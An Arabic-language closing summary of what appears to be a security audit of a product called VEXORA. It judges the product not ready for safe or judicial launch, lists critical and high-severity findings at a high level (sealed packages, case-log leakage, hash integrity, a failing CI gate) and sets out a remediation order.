VEXORA يملك رؤية منتج قوية ومكونات واعدة، لكنه اليوم **أقل من عتبة الإطلاق الآمن**: الثغرات الحرجة في الحزم المختومة واستيرادها، والثغرات العالية في القضية المختومة وتسريب سجل القضايا وصدق نتائج الأسئلة وسلامة الـ hash، إضافة إلى بوابة CI الحمراء وغياب التوقيع/التحديث المُختبر، تجعل الإطلاق الرسمي أو الاستخدام القضائي غير مسؤول. الأولوية المطلقة هي إصلاح C-01 وC-02 ثم H-01 إلى H-10، وبعدها فقط يمكن الحديث عن بيتا مغلقة وإطلاق تجاري. النص الكامل لهذا التقرير هو المرجع، ولم تُعدَّل أي ملفات أخرى في المشروع.
